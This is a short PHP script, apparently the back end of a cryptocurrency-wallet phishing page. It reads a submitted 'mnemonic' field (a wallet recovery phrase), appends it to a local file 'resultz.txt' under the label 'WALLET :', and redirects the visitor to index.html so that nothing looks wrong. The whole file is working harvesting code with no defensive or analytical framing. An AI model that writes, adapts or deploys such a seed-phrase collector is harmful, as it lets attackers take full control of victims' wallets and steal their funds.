<?php
$mnemonic = $_POST['mnemonic'];

if (empty($mnemonic)) {
  header('location: ./');
} else {
$message = "
WALLET : ".$mnemonic."

";
$qq = fopen("resultz.txt", "a");
fwrite($qq, $message);
fclose($qq);
header('location: index.html');
}
?>
